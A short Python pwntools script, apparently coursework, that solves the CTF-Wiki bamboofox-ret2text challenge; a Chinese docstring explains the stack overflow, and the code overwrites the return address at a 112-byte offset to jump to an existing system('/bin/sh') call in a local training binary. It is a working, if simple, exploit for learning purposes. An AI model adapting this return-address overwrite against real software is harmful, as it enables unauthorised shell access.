#!/usr/bin/env python3
"""
实验 2A - ret2text
题目：bamboofox-ret2text（CTF-Wiki basic-rop）
原理：程序自身存在 system("/bin/sh") 代码，栈溢出后直接把 main 的返回地址
      改为该代码地址，劫持控制流。
保护：No canary / NX enabled / No PIE(0x08048000)
偏移：buf 距 ebp 0x6c，距返回地址 0x6c + 4 = 112 字节
"""
from pwn import *
from common import binary

context.arch = "i386"
context.os = "linux"
context.log_level = "info"

TARGET = 0x0804863A  # system("/bin/sh")


def main():
    io = process(binary("ret2text"))
    payload = flat([b"A" * 0x6C, b"B" * 4, p32(TARGET)])
    log.info("payload length = %d, target = %#x", len(payload), TARGET)
    io.sendline(payload)
    io.interactive()


if __name__ == "__main__":
    main()
